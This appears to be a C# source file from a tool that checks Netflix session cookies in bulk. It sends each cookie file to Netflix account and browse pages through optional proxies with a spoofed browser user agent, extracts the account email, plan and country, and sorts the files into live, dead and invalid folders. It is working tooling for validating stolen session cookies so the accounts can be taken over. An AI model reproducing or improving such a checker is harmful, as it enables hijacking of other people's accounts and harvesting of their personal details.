using System.Net;
using System.Text.RegularExpressions;

namespace NetflixCookieParser.Core;

public sealed record FileCheckResult(string FileName, string Verdict, string Detail);

/// <summary>
/// Checks Netflix cookie files via /YourAccount and /browse, extracts account metadata,
/// and sorts checked files into output/live, output/die, or output/invalid.
/// </summary>
public static class NetflixFolderChecker
{
    private const string AccountUrl = "https://www.netflix.com/YourAccount";
    private const string BrowseUrl = "https://www.netflix.com/browse";
    private const string UserAgent =
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";

    private static readonly Regex PlanRegex = new(
        "\"localizedPlanName\"\\s*:\\s*(?:\\{\\s*\"fieldType\"\\s*:\\s*\"String\"\\s*,\\s*\"value\"\\s*:\\s*\"([^\"]+)\"|\"([^\"]+)\")",
        RegexOptions.Compiled);

    private static readonly Regex EmailRegex = new(
        "\"emailAddress\"\\s*:\\s*\"([^\"]+)\"",
        RegexOptions.Compiled);

    private static readonly Regex CountryRegex = new(
        "\"countryOfSignup\"\\s*:\\s*\"([^\"]+)\"",
        RegexOptions.Compiled);

    private static readonly Regex HexEscapeRegex = new(@"\\x([0-9A-Fa-f]{2})", RegexOptions.Compiled);
    private static readonly Regex UnicodeEscapeRegex = new(@"\\u([0-9A-Fa-f]{4})", RegexOptions.Compiled);

    public static FileCheckResult CheckSingleFile(string filePath, string? proxyUri = null, int timeoutSeconds = 20, string? outputRoot = null)
    {
        var label = Path.GetFileName(filePath);
        var header = CookieParser.ParseInputToHeader(filePath);
        FileCheckResult result;

        if (header.StartsWith("INVALID:", StringComparison.Ordinal))
        {
            result = new FileCheckResult(label, "INVALID FORMAT", header["INVALID:".Length..].Trim());
            CopyToOutputFolder(filePath, result.Verdict, outputRoot);
            return result;
        }

        using var handler = new HttpClientHandler
        {
            AllowAutoRedirect = true,
            AutomaticDecompression = DecompressionMethods.All,
            UseCookies = false
        };

        if (!string.IsNullOrWhiteSpace(proxyUri))
        {
            handler.Proxy = new WebProxy(proxyUri);
            handler.UseProxy = true;
        }

        using var client = new HttpClient(handler)
        {
            Timeout = TimeSpan.FromSeconds(timeoutSeconds)
        };
        client.DefaultRequestHeaders.TryAddWithoutValidation("User-Agent", UserAgent);
        client.DefaultRequestHeaders.TryAddWithoutValidation("Accept-Language", "en-US,en;q=0.9");

        result = CheckSingleCookie(client, label, header);
        CopyToOutputFolder(filePath, result.Verdict, outputRoot);
        return result;
    }

    private static FileCheckResult CheckSingleCookie(HttpClient client, string label, string cookieHeader)
    {
        try
        {
            using var accReq = new HttpRequestMessage(HttpMethod.Get, AccountUrl);
            accReq.Headers.TryAddWithoutValidation("Cookie", cookieHeader);
            accReq.Headers.TryAddWithoutValidation("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8");

            using var accResp = client.Send(accReq);
            if (!accResp.IsSuccessStatusCode)
                return new FileCheckResult(label, "DIE", $"http {(int)accResp.StatusCode}");

            var accUri = accResp.RequestMessage?.RequestUri;
            if (accUri == null || !IsNetflixAccountUrl(accUri))
            {
                var reason = accUri != null && IsNetflixLoginUrl(accUri)
                    ? "redirected to login"
                    : $"ended at {accUri?.AbsolutePath ?? "unknown"}";
                return new FileCheckResult(label, "DIE", reason);
            }

            using var browseReq = new HttpRequestMessage(HttpMethod.Get, BrowseUrl);
            browseReq.Headers.TryAddWithoutValidation("Cookie", cookieHeader);
            browseReq.Headers.TryAddWithoutValidation("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8");

            using var browseResp = client.Send(browseReq);
            if (!browseResp.IsSuccessStatusCode)
                return new FileCheckResult(label, "DIE", $"browse http {(int)browseResp.StatusCode}");

            var browseUri = browseResp.RequestMessage?.RequestUri;
            if (browseUri == null || !IsNetflixBrowseUrl(browseUri))
                return new FileCheckResult(label, "DIE", $"browse redirected to {browseUri?.AbsolutePath ?? "unknown"}");

            var body = accResp.Content.ReadAsStringAsync().GetAwaiter().GetResult();
            var detail = ExtractSummaryDetail(body);
            return new FileCheckResult(label, "LIVE", detail);
        }
        catch (Exception ex)
        {
            return new FileCheckResult(label, "DIE", ex.Message);
        }
    }

    private static bool IsNetflixAccountUrl(Uri uri)
    {
        var host = uri.Host.ToLowerInvariant();
        var path = uri.AbsolutePath.TrimEnd('/').ToLowerInvariant();
        return host.EndsWith("netflix.com", StringComparison.Ordinal) && path == "/account";
    }

    private static bool IsNetflixLoginUrl(Uri uri)
    {
        var host = uri.Host.ToLowerInvariant();
        var path = uri.AbsolutePath.TrimEnd('/').ToLowerInvariant();
        return host.EndsWith("netflix.com", StringComparison.Ordinal) && path.EndsWith("/login", StringComparison.Ordinal);
    }

    private static bool IsNetflixBrowseUrl(Uri uri)
    {
        var host = uri.Host.ToLowerInvariant();
        var path = uri.AbsolutePath.TrimEnd('/').ToLowerInvariant();
        return host.EndsWith("netflix.com", StringComparison.Ordinal) && path.StartsWith("/browse", StringComparison.Ordinal);
    }

    private static string ExtractSummaryDetail(string body)
    {
        var parts = new List<string>();

        var emailM = EmailRegex.Match(body);
        if (emailM.Success)
            parts.Add(DecodeEscapes(emailM.Groups[1].Value));

        var planM = PlanRegex.Match(body);
        if (planM.Success)
        {
            var rawPlan = !string.IsNullOrEmpty(planM.Groups[1].Value)
                ? planM.Groups[1].Value
                : planM.Groups[2].Value;
            parts.Add(DecodeEscapes(rawPlan));
        }

        var countryM = CountryRegex.Match(body);
        if (countryM.Success)
            parts.Add(DecodeEscapes(countryM.Groups[1].Value));

        return string.Join(" | ", parts.Where(p => !string.IsNullOrWhiteSpace(p)));
    }

    private static string DecodeEscapes(string s)
    {
        if (string.IsNullOrEmpty(s))
            return string.Empty;

        s = HexEscapeRegex.Replace(s, m => ((char)Convert.ToInt32(m.Groups[1].Value, 16)).ToString());
        s = UnicodeEscapeRegex.Replace(s, m => ((char)Convert.ToInt32(m.Groups[1].Value, 16)).ToString());
        return s.Trim();
    }

    private static void CopyToOutputFolder(string filePath, string verdict, string? outputRoot)
    {
        if (!File.Exists(filePath))
            return;

        var cleanRoot = (outputRoot ?? string.Empty).Trim().Trim('"').Trim();
        var baseDir = Directory.Exists(cleanRoot)
            ? cleanRoot
            : Path.GetDirectoryName(filePath);

        if (string.IsNullOrWhiteSpace(baseDir))
            return;

        var subFolder = verdict switch
        {
            "LIVE" => "live",
            "DIE" => "die",
            _ => "invalid"
        };

        var destDir = Path.Combine(baseDir, "output", subFolder);
        Directory.CreateDirectory(destDir);
        var destFile = Path.Combine(destDir, Path.GetFileName(filePath));
        File.Copy(filePath, destFile, overwrite: true);
    }
}
